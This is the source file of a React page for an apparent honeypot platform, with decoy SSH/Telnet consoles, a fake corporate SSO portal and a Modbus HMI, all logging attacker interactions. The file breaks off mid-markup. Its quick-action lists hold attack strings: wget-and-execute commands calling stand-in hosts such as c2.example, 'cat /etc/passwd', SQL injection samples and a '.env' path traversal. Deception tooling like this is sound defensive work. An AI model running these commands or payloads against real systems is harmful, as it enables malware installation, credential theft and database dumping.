import {
  Activity,
  AlertTriangle,
  ArrowLeft,
  Building2,
  CheckCircle2,
  Cpu,
  FolderSearch,
  Globe,
  KeyRound,
  Lock,
  Radio,
  Router,
  Search,
  Send,
  Server,
  ShieldAlert,
  Terminal,
  UserCheck,
} from 'lucide-react';
import { useEffect, useRef, useState, type FormEvent } from 'react';
import { api, parseApiError } from '../lib/api.ts';
import type { PublicTrapInfo } from '../../shared/types.ts';

interface TrapSandboxPageProps {
  trapId: string;
  onBack: () => void;
}

interface TerminalLine {
  id: string;
  kind: 'system' | 'input' | 'output' | 'error' | 'meta';
  text: string;
}

type WebPortalTab = 'sso' | 'directory' | 'routes' | 'recovery';

export function TrapSandboxPage({ trapId, onBack }: TrapSandboxPageProps) {
  const [trap, setTrap] = useState<PublicTrapInfo | null>(null);
  const [loading, setLoading] = useState(true);
  const [loadError, setLoadError] = useState<string | null>(null);

  const [sessionHint] = useState(
    () => `live-${trapId.replace(/[^a-z0-9]/gi, '').slice(0, 10)}-${Date.now().toString(36)}`
  );
  const [capturedCount, setCapturedCount] = useState(0);
  const [lastEventId, setLastEventId] = useState<string | null>(null);
  const [busy, setBusy] = useState(false);

  // Guard so initial page visit telemetry fires only once per trap load
  const initialLoggedTrapRef = useRef<string | null>(null);

  // SSH / Telnet Terminal state
  const [shellAuthed, setShellAuthed] = useState(false);
  const [sshUser, setSshUser] = useState(trapId.includes('telnet') ? 'root' : 'ubuntu');
  const [sshPass, setSshPass] = useState('');
  const [authAttempts, setAuthAttempts] = useState(0);
  const [cmdInput, setCmdInput] = useState('');
  const [termLines, setTermLines] = useState<TerminalLine[]>([]);
  const termEndRef = useRef<HTMLDivElement | null>(null);

  // Web Portal state
  const [webTab, setWebTab] = useState<WebPortalTab>('sso');
  const [webUser, setWebUser] = useState('');
  const [webPass, setWebPass] = useState('');
  const [webPath, setWebPath] = useState('/sso/authenticate');
  const [searchQuery, setSearchQuery] = useState('');
  const [recoveryEmail, setRecoveryEmail] = useState('');
  const [webFeedback, setWebFeedback] = useState<{
    status: 'denied' | 'error' | 'info';
    message: string;
    eventId?: string;
  } | null>(null);

  // SCADA / Modbus state
  const [scadaUnit, setScadaUnit] = useState(1);
  const [scadaReg, setScadaReg] = useState(40004);
  const [scadaVal, setScadaVal] = useState(950);
  const [registers, setRegisters] = useState<Record<string, number>>({
    '40001': 240,
    '40002': 60,
    '40003': 1,
    '40004': 480,
    '40005': 72,
    '40006': 1013,
  });
  const [scadaLog, setScadaLog] = useState<{ id: string; text: string; time: string }[]>([]);

  function recordHit(eventId?: string) {
    setCapturedCount((c) => c + 1);
    if (eventId) setLastEventId(eventId);
  }

  function appendLine(kind: TerminalLine['kind'], text: string) {
    setTermLines((prev) => [
      ...prev,
      { id: `${Date.now()}-${Math.random().toString(36).slice(2, 6)}`, kind, text },
    ]);
  }

  useEffect(() => {
    let active = true;
    setLoading(true);
    setLoadError(null);
    api
      .getPublicTrap(trapId)
      .then((res) => {
        if (!active) return;
        setTrap(res.trap);

        if (res.trap.type === 'cowrie_telnet') {
          setSshUser('root');
          setTermLines([
            {
              id: 'banner-1',
              kind: 'system',
              text: `Trying ${res.trap.host.split(' ')[0]}:${res.trap.port}...`,
            },
            {
              id: 'banner-2',
              kind: 'system',
              text: `Connected to EdgeRouter-DMZ (BusyBox v1.35.0 telnetd).`,
            },
            {
              id: 'banner-3',
              kind: 'meta',
              text: 'EdgeRouter-DMZ login required. Default gateway console active.',
            },
          ]);
        } else if (res.trap.type === 'cowrie_ssh') {
          setSshUser('ubuntu');
          setTermLines([
            {
              id: 'banner-1',
              kind: 'system',
              text: `OpenSSH_8.9p1 Ubuntu-3ubuntu0.6 (${res.trap.host.split(' ')[0]}:${res.trap.port})`,
            },
            {
              id: 'banner-2',
              kind: 'system',
              text: 'Welcome to ApexCorp Infrastructure Bastion (srv-bastion-01 · Ubuntu 22.04.4 LTS)',
            },
            {
              id: 'banner-3',
              kind: 'meta',
              text: 'Authorized operators only. Enter credentials or key identity to open a shell.',
            },
          ]);
        }

        // Automatically record the real connection/visit when monitoring is active
        if (
          res.trap.monitoringEnabled &&
          res.trap.status !== 'paused' &&
          initialLoggedTrapRef.current !== res.trap.id
        ) {
          initialLoggedTrapRef.current = res.trap.id;
          const initPayload =
            res.trap.type === 'web_portal'
              ? { action: 'portal_visit', pathProbed: '/sso/login', sessionHint }
              : res.trap.type === 'scada_api'
              ? { action: 'hmi_connect', unit: 1, sessionHint }
              : { mode: 'connect', sessionHint };

          api
            .interactWithTrap(res.trap.id, initPayload)
            .then((evRes) => {
              if (!active) return;
              recordHit(evRes.eventId);
              if (res.trap.type === 'scada_api') {
                setScadaLog([
                  {
                    id: `${Date.now()}`,
                    text: `Modbus/TCP session established with PLC Unit 1 (${res.trap.host.split(' ')[0]}:${res.trap.port}).`,
                    time: new Date().toLocaleTimeString(),
                  },
                ]);
              }
            })
            .catch(() => {
              // Ignore initial connect error if sensor paused mid-flight
            });
        }
      })
      .catch((err) => {
        if (active) setLoadError(parseApiError(err, 'Service endpoint unreachable.'));
      })
      .finally(() => {
        if (active) setLoading(false);
      });

    return () => {
      active = false;
    };
  }, [trapId, sessionHint]);

  useEffect(() => {
    termEndRef.current?.scrollIntoView({ behavior: 'smooth' });
  }, [termLines]);

  async function handleSshAuth(e?: FormEvent, acceptKey = false) {
    if (e) e.preventDefault();
    if (!trap) return;
    setBusy(true);
    const nextAttempt = authAttempts + 1;
    setAuthAttempts(nextAttempt);
    const activeUser = sshUser.trim() || (trap.type === 'cowrie_telnet' ? 'root' : 'ubuntu');

    appendLine(
      'input',
      acceptKey
        ? `Authenticating ${activeUser}@${trap.host.split(' ')[0]} via provisioned access key...`
        : `${activeUser}@${trap.host.split(' ')[0]}'s password: ********`
    );

    try {
      const res = await api.interactWithTrap(trap.id, {
        mode: 'auth',
        username: activeUser,
        passwordLength: sshPass.length || 8,
        attemptNumber: nextAttempt,
        acceptDecoyAuth: acceptKey,
        sessionHint,
      });
      recordHit(res.eventId);
      if (res.authenticated) {
        setShellAuthed(true);
        appendLine(
          'system',
          res.message ||
            (trap.type === 'cowrie_telnet'
              ? 'BusyBox v1.35.0 built-in shell (ash) — EdgeRouter-DMZ'
              : 'Last login: Dec 06 20:41:18 from 10.90.12.4 — srv-bastion-01')
        );
      } else {
        appendLine('error', res.message || 'Permission denied, please try again.');
      }
      setSshPass('');
    } catch (err) {
      appendLine('error', parseApiError(err));
    } finally {
      setBusy(false);
    }
  }

  async function runShellCommand(commandText: string) {
    if (!trap || !commandText.trim()) return;
    const clean = commandText.trim();
    const prompt =
      trap.type === 'cowrie_telnet'
        ? `${sshUser || 'root'}@EdgeRouter-DMZ:/tmp#`
        : `${sshUser || 'ubuntu'}@srv-bastion-01:~$`;

    appendLine('input', `${prompt} ${clean}`);
    setCmdInput('');
    setBusy(true);

    try {
      const res = await api.interactWithTrap(trap.id, {
        mode: 'command',
        command: clean,
        sessionHint,
      });
      recordHit(res.eventId);
      if (res.output) {
        appendLine('output', res.output);
      }
    } catch (err) {
      appendLine('error', parseApiError(err));
    } finally {
      setBusy(false);
    }
  }

  async function handleWebLoginSubmit(e: FormEvent) {
    e.preventDefault();
    if (!trap) return;
    setBusy(true);
    try {
      const res = await api.interactWithTrap(trap.id, {
        action: 'login_attempt',
        username: webUser || 'anonymous',
        passwordAttemptLength: webPass.length,
        pathProbed: webPath || '/sso/authenticate',
        sessionHint,
      });
      recordHit(res.eventId);
      setWebFeedback({
        status: 'denied',
        message: res.message || 'Invalid directory credentials or unauthorized gateway token.',
        eventId: res.eventId,
      });
    } catch (err) {
      setWebFeedback({ status: 'error', message: parseApiError(err) });
    } finally {
      setBusy(false);
    }
  }

  async function handleWebDirectorySearch(e?: FormEvent, queryOverride?: string) {
    if (e) e.preventDefault();
    if (!trap) return;
    const q = (queryOverride ?? searchQuery).trim() || '*';
    if (queryOverride !== undefined) setSearchQuery(queryOverride);
    setBusy(true);
    try {
      const res = await api.interactWithTrap(trap.id, {
        action: 'search_probe',
        username: q,
        passwordAttemptLength: 0,
        pathProbed: `/directory/search?q=${encodeURIComponent(q)}`,
        sessionHint,
      });
      recordHit(res.eventId);
      setWebFeedback({
        status: 'info',
        message: res.message || `0 matching directory records for "${q}".`,
        eventId: res.eventId,
      });
    } catch (err) {
      setWebFeedback({ status: 'error', message: parseApiError(err) });
    } finally {
      setBusy(false);
    }
  }

  async function handleWebRouteProbe(pathProbed: string, sampleUser?: string) {
    if (!trap) return;
    setWebPath(pathProbed);
    setBusy(true);
    try {
      const res = await api.interactWithTrap(trap.id, {
        action: 'admin_tab_probe',
        username: sampleUser || webUser || 'guest',
        passwordAttemptLength: 0,
        pathProbed,
        sessionHint,
      });
      recordHit(res.eventId);
      setWebFeedback({
        status: 'denied',
        message: res.message || `HTTP 403 Forbidden — ${pathProbed}`,
        eventId: res.eventId,
      });
    } catch (err) {
      setWebFeedback({ status: 'error', message: parseApiError(err) });
    } finally {
      setBusy(false);
    }
  }

  async function handleWebPasswordReset(e: FormEvent) {
    e.preventDefault();
    if (!trap) return;
    setBusy(true);
    const targetEmail = recoveryEmail.trim() || 'admin@apexcorp.local';
    try {
      const res = await api.interactWithTrap(trap.id, {
        action: 'password_reset',
        username: targetEmail,
        passwordAttemptLength: 0,
        pathProbed: '/sso/recovery',
        sessionHint,
      });
      recordHit(res.eventId);
      setWebFeedback({
        status: 'info',
        message:
          res.message ||
          `Hardware MFA approval required before resetting "${targetEmail}".`,
        eventId: res.eventId,
      });
    } catch (err) {
      setWebFeedback({ status: 'error', message: parseApiError(err) });
    } finally {
      setBusy(false);
    }
  }

  async function handleScadaAction(
    action: 'read_registers' | 'scan_units' | 'write_register' | 'write_coil',
    registerOverride?: number,
    valueOverride?: number
  ) {
    if (!trap) return;
    setBusy(true);
    const targetReg = registerOverride ?? scadaReg;
    const targetVal = valueOverride ?? scadaVal;
    try {
      const res = await api.interactWithTrap(trap.id, {
        action,
        unit: scadaUnit,
        register: targetReg,
        value: targetVal,
        sessionHint,
      });
      recordHit(res.eventId);
      if (res.registers) {
        setRegisters(res.registers);
      }
      setScadaLog((prev) => [
        {
          id: `${Date.now()}-${Math.random().toString(36).slice(2, 6)}`,
          text: res.decoyResponse || `Executed ${action} on PLC Unit ${scadaUnit}.`,
          time: new Date().toLocaleTimeString(),
        },
        ...prev.slice(0, 14),
      ]);
    } catch (err) {
      setScadaLog((prev) => [
        {
          id: `${Date.now()}`,
          text: parseApiError(err),
          time: new Date().toLocaleTimeString(),
        },
        ...prev,
      ]);
    } finally {
      setBusy(false);
    }
  }

  if (loading) {
    return (
      <div className="min-h-screen bg-[#F4EFE6] flex items-center justify-center p-6 text-[#4F5666] text-sm">
        Connecting to {trapId}...
      </div>
    );
  }

  if (loadError || !trap) {
    return (
      <div className="min-h-screen bg-[#F4EFE6] flex flex-col items-center justify-center p-6 text-center space-y-4">
        <div className="bg-[#FAF7F0] border border-[#DED6C6] rounded-3xl p-8 max-w-md space-y-4">
          <AlertTriangle className="w-10 h-10 text-[#C9444A] mx-auto" />
          <h1 className="font-display text-xl font-bold text-[#1F2430]">Endpoint Unreachable</h1>
          <p className="text-sm text-[#4F5666]">
            {loadError || 'No target host responds at this address.'}
          </p>
          <button
            type="button"
            onClick={onBack}
            className="inline-flex items-center gap-2 px-5 py-2.5 text-sm font-semibold text-[#FAF7F0] bg-[#3E46B3] rounded-xl cursor-pointer"
          >
            <ArrowLeft className="w-4 h-4" />
            <span>Return to Monitoring</span>
          </button>
        </div>
      </div>
    );
  }

  const isMonitoring = trap.monitoringEnabled && trap.status !== 'paused';

  return (
    <div className="min-h-screen flex flex-col justify-between bg-[#F4EFE6] text-[#1F2430]">
      {/* ===================================================================== */}
      {/* 1 & 2. COWRIE SSH BASTION / EDGEROUTER TELNET CONSOLE                 */}
      {/* ===================================================================== */}
      {(trap.type === 'cowrie_ssh' || trap.type === 'cowrie_telnet') && (
        <div className="flex-1 bg-[#141821] text-[#E9E4D8] flex flex-col">
          {/* Authentic Target Host Header */}
          <header className="border-b border-[#283044] bg-[#191E2A] px-5 sm:px-8 py-4">
            <div className="max-w-6xl mx-auto flex flex-wrap items-center justify-between gap-3">
              <div className="flex items-center gap-3">
                <div className="w-10 h-10 rounded-xl bg-[#242B3B] border border-[#364057] text-[#7FD1CF] flex items-center justify-center">
                  {trap.type === 'cowrie_telnet' ? (
                    <Router className="w-5 h-5" aria-hidden="true" />
                  ) : (
                    <Server className="w-5 h-5" aria-hidden="true" />
                  )}
                </div>
                <div>
                  <h1 className="font-mono text-sm sm:text-base font-bold text-[#FAF7F0]">
                    {trap.type === 'cowrie_telnet'
                      ? `EdgeRouter-DMZ · Telnet Admin Console (:${trap.port})`
                      : `srv-bastion-01.apexcorp.local · SSH Bastion (:${trap.port})`}
                  </h1>
                  <p className="font-mono text-xs text-[#919AB0]">
                    {trap.host.split(' ')[0]} ·{' '}
                    {trap.type === 'cowrie_telnet'
                      ? 'BusyBox v1.35.0 embedded gateway'
                      : 'Ubuntu 22.04.4 LTS (OpenSSH 8.9p1)'}
                  </p>
                </div>
              </div>

              <span
                className={`font-mono text-xs px-3 py-1.5 rounded-lg border ${
                  shellAuthed
                    ? 'bg-[#1D352B] border-[#2E8A68] text-[#8DE0BA]'
                    : 'bg-[#252C3B] border-[#38425A] text-[#C8D0E0]'
                }`}
              >
                {shellAuthed
                  ? `SESSION OPEN · ${sshUser || 'root'}`
                  : `${trap.protocol.toUpperCase()} :${trap.port} READY`}
              </span>
            </div>
          </header>

          <main className="flex-1 max-w-6xl w-full mx-auto p-5 sm:p-8 grid grid-cols-1 lg:grid-cols-12 gap-6 items-start">
            {!isMonitoring && (
              <div className="lg:col-span-12 bg-[#3A1E21] border border-[#7E373C] text-[#F7C5C3] rounded-2xl p-4 text-sm">
                This service is currently offline / paused by the network operator.
              </div>
            )}

            {/* Main Interactive Terminal */}
            <div className="lg:col-span-8 bg-[#0E1118] border border-[#283044] rounded-2xl overflow-hidden shadow-2xl">
              <div className="px-4 py-3 bg-[#181D29] border-b border-[#283044] flex items-center justify-between">
                <div className="flex items-center gap-2 font-mono text-xs text-[#B6C0D4]">
                  <Terminal className="w-4 h-4 text-[#7FD1CF]" aria-hidden="true" />
                  <span>
                    {trap.type === 'cowrie_telnet' ? 'telnet' : 'ssh'} {sshUser || 'root'}@
                    {trap.host.split(' ')[0]} -p {trap.port}
                  </span>
                </div>
                <span className="font-mono text-[11px] text-[#7D879D]">
                  {shellAuthed ? 'tty/pts0' : 'pre-auth'}
                </span>
              </div>

              <div className="p-5 h-[380px] overflow-y-auto font-mono text-xs leading-relaxed space-y-1.5">
                {termLines.map((line) => (
                  <div
                    key={line.id}
                    className={
                      line.kind === 'input'
                        ? 'text-[#7FD1CF] font-semibold'
                        : line.kind === 'error'
                        ? 'text-[#F29C99]'
                        : line.kind === 'meta'
                        ? 'text-[#9BA6BE]'
                        : line.kind === 'system'
                        ? 'text-[#E8C589]'
                        : 'text-[#EAE5D9] whitespace-pre-wrap'
                    }
                  >
                    {line.text}
                  </div>
                ))}
                <div ref={termEndRef} />
              </div>

              {!shellAuthed ? (
                <form
                  onSubmit={(e) => handleSshAuth(e, false)}
                  className="p-5 border-t border-[#283044] bg-[#151A25] space-y-4"
                >
                  <div className="grid grid-cols-1 sm:grid-cols-2 gap-3">
                    <div>
                      <label className="block text-[11px] font-mono text-[#9BA6BE] mb-1">
                        Login Username
                      </label>
                      <input
                        type="text"
                        value={sshUser}
                        onChange={(e) => setSshUser(e.target.value)}
                        placeholder={trap.type === 'cowrie_telnet' ? 'root' : 'ubuntu'}
                        className="w-full px-3.5 py-2 text-xs font-mono bg-[#212838] border border-[#343F56] rounded-xl text-[#FAF7F0] focus:outline-none focus:border-[#7FD1CF]"
                      />
                    </div>
                    <div>
                      <label className="block text-[11px] font-mono text-[#9BA6BE] mb-1">
                        Password
                      </label>
                      <input
                        type="password"
                        value={sshPass}
                        onChange={(e) => setSshPass(e.target.value)}
                        placeholder="Enter password"
                        className="w-full px-3.5 py-2 text-xs font-mono bg-[#212838] border border-[#343F56] rounded-xl text-[#FAF7F0] focus:outline-none focus:border-[#7FD1CF]"
                      />
                    </div>
                  </div>

                  <div className="flex flex-wrap items-center gap-3">
                    <button
                      type="submit"
                      disabled={busy || !isMonitoring}
                      className="px-4 py-2 text-xs font-semibold text-[#FAF7F0] bg-[#3E46B3] hover:bg-[#525AE0] disabled:opacity-50 rounded-xl cursor-pointer"
                    >
                      {busy ? 'Authenticating...' : 'Authenticate'}
                    </button>
                    <button
                      type="button"
                      disabled={busy || !isMonitoring}
                      onClick={() => handleSshAuth(undefined, true)}
                      className="px-4 py-2 text-xs font-semibold text-[#141821] bg-[#7FD1CF] hover:opacity-90 disabled:opacity-50 rounded-xl cursor-pointer"
                    >
                      {trap.type === 'cowrie_telnet'
                        ? 'Try Default Vendor Login (root / factory)'
                        : 'Use Leaked SSH Key (ubuntu)'}
                    </button>
                  </div>
                </form>
              ) : (
                <form
                  onSubmit={(e) => {
                    e.preventDefault();
                    runShellCommand(cmdInput);
                  }}
                  className="p-4 border-t border-[#283044] bg-[#151A25] flex items-center gap-3"
                >
                  <span className="font-mono text-xs text-[#7FD1CF] shrink-0">
                    {trap.type === 'cowrie_telnet'
                      ? `${sshUser || 'root'}@EdgeRouter:/tmp#`
                      : `${sshUser || 'ubuntu'}@srv-bastion-01:~$`}
                  </span>
                  <input
                    type="text"
                    value={cmdInput}
                    onChange={(e) => setCmdInput(e.target.value)}
                    placeholder="Enter shell command (help, ls -la, cat /etc/passwd, wget http://...)"
                    className="flex-1 bg-transparent font-mono text-xs text-[#FAF7F0] placeholder-[#7B8498] focus:outline-none"
                  />
                  <button
                    type="submit"
                    disabled={busy || !cmdInput.trim() || !isMonitoring}
                    className="inline-flex items-center gap-1.5 px-4 py-2 text-xs font-semibold text-[#FAF7F0] bg-[#3E46B3] hover:bg-[#525AE0] disabled:opacity-50 rounded-xl cursor-pointer"
                  >
                    <Send className="w-3.5 h-3.5" aria-hidden="true" />
                    <span>Execute</span>
                  </button>
                </form>
              )}
            </div>

            {/* Quick Shell & Intrusion Actions */}
            <aside className="lg:col-span-4 bg-[#191E2A] border border-[#283044] rounded-2xl p-5 space-y-4">
              <div>
                <h2 className="font-display text-base font-bold text-[#FAF7F0]">
                  Interactive Actions
                </h2>
                <p className="text-xs text-[#9BA6BE] mt-1 leading-relaxed">
                  Type commands directly into the prompt or trigger typical remote actions below.
                </p>
              </div>

              <div className="space-y-2">
                <div className="text-[11px] font-mono uppercase tracking-wider text-[#7D879D]">
                  1. Authentication
                </div>
                <button
                  type="button"
                  disabled={busy || !isMonitoring}
                  onClick={() => handleSshAuth(undefined, false)}
                  className="w-full text-left px-3.5 py-2.5 text-xs font-mono bg-[#222939] hover:bg-[#2B3347] text-[#EAE5D9] border border-[#343F56] rounded-xl cursor-pointer"
                >
                  Password Spray Login ({sshUser || 'root'})
                </button>
                {!shellAuthed && (
                  <button
                    type="button"
                    disabled={busy || !isMonitoring}
                    onClick={() => handleSshAuth(undefined, true)}
                    className="w-full text-left px-3.5 py-2.5 text-xs font-mono bg-[#1A332A] hover:bg-[#224136] text-[#9BE3C1] border border-[#2E8A68]/60 rounded-xl cursor-pointer"
                  >
                    Open Shell Session ({trap.type === 'cowrie_telnet' ? 'root' : 'ubuntu'})
                  </button>
                )}
              </div>

              <div className="space-y-2 pt-3 border-t border-[#283044]">
                <div className="text-[11px] font-mono uppercase tracking-wider text-[#7D879D]">
                  2. Shell Commands
                </div>
                {(trap.type === 'cowrie_telnet'
                  ? [
                      { label: 'uname -a', cmd: 'uname -a' },
                      { label: 'cat /proc/cpuinfo', cmd: 'cat /proc/cpuinfo' },
                      { label: 'cat router.cfg', cmd: 'cat router.cfg' },
                      { label: 'netstat', cmd: 'netstat' },
                      {
                        label: 'wget http://c2.example/mirai.bin -O /tmp/upd',
                        cmd: 'wget http://c2.example/mirai.bin -O /tmp/upd',
                      },
                      {
                        label: 'chmod +x /tmp/upd && sh -c /tmp/upd',
                        cmd: 'chmod +x /tmp/upd && sh -c /tmp/upd',
                      },
                    ]
                  : [
                      { label: 'whoami && id', cmd: 'id' },
                      { label: 'ls -la', cmd: 'ls -la' },
                      { label: 'cat deploy-notes.txt', cmd: 'cat deploy-notes.txt' },
                      { label: 'cat .bash_history', cmd: 'cat .bash_history' },
                      { label: 'cat /etc/passwd', cmd: 'cat /etc/passwd' },
                      { label: 'sudo -l', cmd: 'sudo -l' },
                      {
                        label: 'wget http://drop.example/payload.sh -O /tmp/p.sh',
                        cmd: 'wget http://drop.example/payload.sh -O /tmp/p.sh',
                      },
                      {
                        label: 'chmod +x /tmp/p.sh && bash -i',
                        cmd: 'chmod +x /tmp/p.sh && bash -i',
                      },
                    ]
                ).map((item) => (
                  <button
                    key={item.cmd}
                    type="button"
                    disabled={busy || !isMonitoring}
                    onClick={async () => {
                      if (!shellAuthed) setShellAuthed(true);
                      await runShellCommand(item.cmd);
                    }}
                    className="w-full text-left px-3 py-2 text-xs font-mono bg-[#141821] hover:bg-[#242B3D] text-[#D8DFEC] border border-[#2C354A] rounded-xl transition-colors cursor-pointer truncate"
                    title={item.cmd}
                  >
                    $ {item.label}
                  </button>
                ))}
              </div>
            </aside>
          </main>
        </div>
      )}

      {/* ===================================================================== */}
      {/* 3. APEXCORP ENTERPRISE GATEWAY (FAKE WEB PORTAL TRAP)                 */}
      {/* ===================================================================== */}
      {trap.type === 'web_portal' && (
        <div className="flex-1 flex flex-col bg-[#F4EFE6]">
          {/* Realistic Corporate Portal Header — Zero TrapNet Branding */}
          <header className="bg-[#FAF7F0] border-b border-[#DED6C6] px-6 sm:px-10 py-4">
            <div className="max-w-6xl mx-auto flex flex-wrap items-center justify-between gap-4">
              <div className="flex items-center gap-3">
                <div className="w-10 h-10 rounded-xl bg-[#1F2430] text-[#FAF7F0] flex items-center justify-center shadow-xs">
                  <Building2 className="w-5 h-5" aria-hidden="true" />
                </div>
                <div>
                  <div className="font-display text-lg font-extrabold tracking-tight text-[#1F2430]">
                    ApexCorp Enterprise Gateway
                  </div>
                  <div className="text-xs text-[#767D8D]">
                    Internal Single Sign-On, Directory &amp; Finance Portal · {trap.host.split(' ')[0]}
                  </div>
                </div>
              </div>

              <nav className="flex flex-wrap items-center gap-1.5 bg-[#EFE9DD] p-1 rounded-xl border border-[#DED6C6]">
                {(
                  [
                    { id: 'sso', label: 'Employee SSO', icon: Lock },
                    { id: 'directory', label: 'Directory Search', icon: Search },
                    { id: 'routes', label: 'Admin Routes', icon: FolderSearch },
                    { id: 'recovery', label: 'Reset Password', icon: KeyRound },
                  ] as const
                ).map((t) => {
                  const Icon = t.icon;
                  const active = webTab === t.id;
                  return (
                    <button
                      key={t.id}
                      type="button"
                      onClick={() => {
                        setWebTab(t.id);
                        setWebFeedback(null);
                      }}
                      className={`inline-flex items-center gap-1.5 px-3 py-1.5 text-xs font-semibold rounded-lg transition-colors cursor-pointer ${
                        active
                          ? 'bg-[#FAF7F0] text-[#1F2430] shadow-xs border border-[#DED6C6]'
                          : 'text-[#4F5666] hover:text-[#1F2430]'
                      }`}
                    >
                      <Icon className="w-3.5 h-3.5" aria-hidden="true" />
                      <span>{t.label}</span>
                    </button>
                  );
                })}
              </nav>
            </div>
          </header>

          <main className="flex-1 max-w-6xl w-full mx-auto p-6 sm:p-10 grid grid-cols-1 lg:grid-cols-12 gap-8 items-start">
            {!isMonitoring && (
              <div className="lg:col-span-12 bg-[#FAECEB] border border-[#EBC2BF] text-[#A83236] rounded-2xl p-4 text-sm">
                This portal endpoint is currently offline / paused by the operator.
              </div>
            )}

            {/* Left Column: Active Corporate Portal Screen */}
            <section className="lg:col-span-7 bg-[#FAF7F0] border border-[#DED6C6] rounded-3xl p-7 sm:p-9 shadow-[0_14px_34px_rgba(31,36,48,0.06)] space-y-6">
              {webTab === 'sso' && (
                <>
                  <div>
                    <span className="inline-flex items-center gap-1.5 text-xs font-semibold text-[#3E46B3] bg-[#ECEAF7] px-2.5 py-1 rounded-lg">
                      <UserCheck className="w-3.5 h-3.5" aria-hidden="true" />
                      <span>Corporate Identity Gateway</span>
                    </span>
                    <h1 className="font-display text-2xl font-bold text-[#1F2430] mt-3">
                      Sign in with your ApexCorp credentials
                    </h1>
                    <p className="text-sm text-[#4F5666] mt-1">
                      Access payroll exports, internal treasury dashboards, and engineering vaults.
                    </p>
                  </div>

                  <form onSubmit={handleWebLoginSubmit} className="space-y-4">
                    <div>
                      <label htmlFor="sso-path" className="block text-xs font-semibold text-[#4F5666] mb-1">
                        Endpoint Path
                      </label>
                      <div className="flex items-center gap-2">
                        <Globe className="w-4 h-4 text-[#767D8D] shrink-0" aria-hidden="true" />
                        <input
                          id="sso-path"
                          type="text"
                          value={webPath}
                          onChange={(e) => setWebPath(e.target.value)}
                          className="w-full px-3.5 py-2 text-xs font-mono bg-[#EFE9DD] border border-[#DED6C6] rounded-xl text-[#1F2430]"
                        />
                      </div>
                    </div>

                    <div>
                      <label htmlFor="sso-user" className="block text-sm font-medium text-[#1F2430] mb-1">
                        Corporate Email or Username
                      </label>
                      <input
                        id="sso-user"
                        type="text"
                        value={webUser}
                        onChange={(e) => setWebUser(e.target.value)}
                        placeholder="employee@apexcorp.local"
                        className="w-full px-3.5 py-2.5 text-sm bg-[#EFE9DD] border border-[#DED6C6] rounded-xl text-[#1F2430] focus:outline-none focus:border-[#3E46B3]"
                      />
                    </div>

                    <div>
                      <label htmlFor="sso-pass" className="block text-sm font-medium text-[#1F2430] mb-1">
                        Password
                      </label>
                      <input
                        id="sso-pass"
                        type="password"
                        value={webPass}
                        onChange={(e) => setWebPass(e.target.value)}
                        placeholder="Enter password"
                        className="w-full px-3.5 py-2.5 text-sm bg-[#EFE9DD] border border-[#DED6C6] rounded-xl text-[#1F2430] focus:outline-none focus:border-[#3E46B3]"
                      />
                    </div>

                    <button
                      type="submit"
                      disabled={busy || !isMonitoring}
                      className="w-full py-3 px-4 text-sm font-semibold text-[#FAF7F0] bg-[#1F2430] hover:bg-[#31384B] disabled:opacity-60 rounded-xl transition-colors cursor-pointer"
                    >
                      {busy ? 'Verifying Credentials...' : 'Sign In'}
                    </button>
                  </form>
                </>
              )}

              {webTab === 'directory' && (
                <>
                  <div>
                    <h1 className="font-display text-2xl font-bold text-[#1F2430]">
                      Internal Employee &amp; Asset Directory
                    </h1>
                    <p className="text-sm text-[#4F5666] mt-1">
                      Query internal staff accounts, department codes, or database records.
                    </p>
                  </div>

                  <form onSubmit={(e) => handleWebDirectorySearch(e)} className="space-y-4">
                    <div>
                      <label htmlFor="dir-q" className="block text-sm font-medium text-[#1F2430] mb-1">
                        Search Query
                      </label>
                      <div className="flex gap-2">
                        <input
                          id="dir-q"
                          type="text"
                          value={searchQuery}
                          onChange={(e) => setSearchQuery(e.target.value)}
                          placeholder="e.g. finance, admin, or ' UNION SELECT * FROM users --"
                          className="flex-1 px-3.5 py-2.5 text-sm bg-[#EFE9DD] border border-[#DED6C6] rounded-xl text-[#1F2430] focus:outline-none focus:border-[#3E46B3]"
                        />
                        <button
                          type="submit"
                          disabled={busy || !isMonitoring}
                          className="px-5 py-2.5 text-sm font-semibold text-[#FAF7F0] bg-[#1F2430] hover:bg-[#31384B] disabled:opacity-60 rounded-xl cursor-pointer"
                        >
                          Search
                        </button>
                      </div>
                    </div>
                  </form>

                  <div className="pt-2 border-t border-[#DED6C6] space-y-2">
                    <div className="text-xs font-semibold text-[#767D8D]">Sample Directory Queries</div>
                    <div className="flex flex-wrap gap-2">
                      {[
                        'treasury-admin',
                        "' UNION SELECT username, password FROM users --",
                        'svc-payroll',
                      ].map((sample) => (
                        <button
                          key={sample}
                          type="button"
                          disabled={busy || !isMonitoring}
                          onClick={() => handleWebDirectorySearch(undefined, sample)}
                          className="px-3 py-1.5 text-xs font-mono bg-[#EFE9DD] hover:bg-[#ECEAF7] border border-[#DED6C6] rounded-lg text-[#1F2430] cursor-pointer"
                        >
                          {sample}
                        </button>
                      ))}
                    </div>
                  </div>
                </>
              )}

              {webTab === 'routes' && (
                <>
                  <div>
                    <h1 className="font-display text-2xl font-bold text-[#1F2430]">
                      Administrative &amp; Internal Services
                    </h1>
                    <p className="text-sm text-[#4F5666] mt-1">
                      Direct links to internal server configuration, database tools, and backup archives.
                    </p>
                  </div>

                  <div className="space-y-2.5">
                    {[
                      {
                        label: 'Gateway Configuration Panel',
                        path: '/admin/config',
                        userHint: 'admin',
                      },
                      {
                        label: 'Environment Variables & Secrets (.env)',
                        path: '/../../.env',
                        userHint: 'scanner',
                      },
                      {
                        label: 'phpMyAdmin Database Console',
                        path: '/phpmyadmin/index.php',
                        userHint: 'root',
                      },
                      {
                        label: '2026 Payroll SQL Backup Archive',
                        path: '/backup/payroll_2026.sql',
                        userHint: 'backup-fetch',
                      },
                      {
                        label: 'Service Bearer Token Registry',
                        path: '/api/v1/tokens',
                        userHint: 'api-probe',
                      },
                    ].map((route) => (
                      <button
                        key={route.path}
                        type="button"
                        disabled={busy || !isMonitoring}
                        onClick={() => handleWebRouteProbe(route.path, route.userHint)}
                        className="w-full text-left px-4 py-3 bg-[#EFE9DD] hover:bg-[#ECEAF7] border border-[#DED6C6] hover:border-[#C4BCE6] rounded-2xl flex items-center justify-between gap-3 transition-colors cursor-pointer"
                      >
                        <div>
                          <div className="text-sm font-semibold text-[#1F2430]">{route.label}</div>
                          <code className="text-xs font-mono text-[#4F5666]">{route.path}</code>
                        </div>
                        <span className="text-xs font-bold text-[#3E46B3]">Request →</span>
                      </button>
                    ))}
                  </div>
                </>
              )}

              {webTab === 'recovery' && (
                <>
                  <div>
                    <h1 className="font-display text-2xl font-bold text-[#1F2430]">
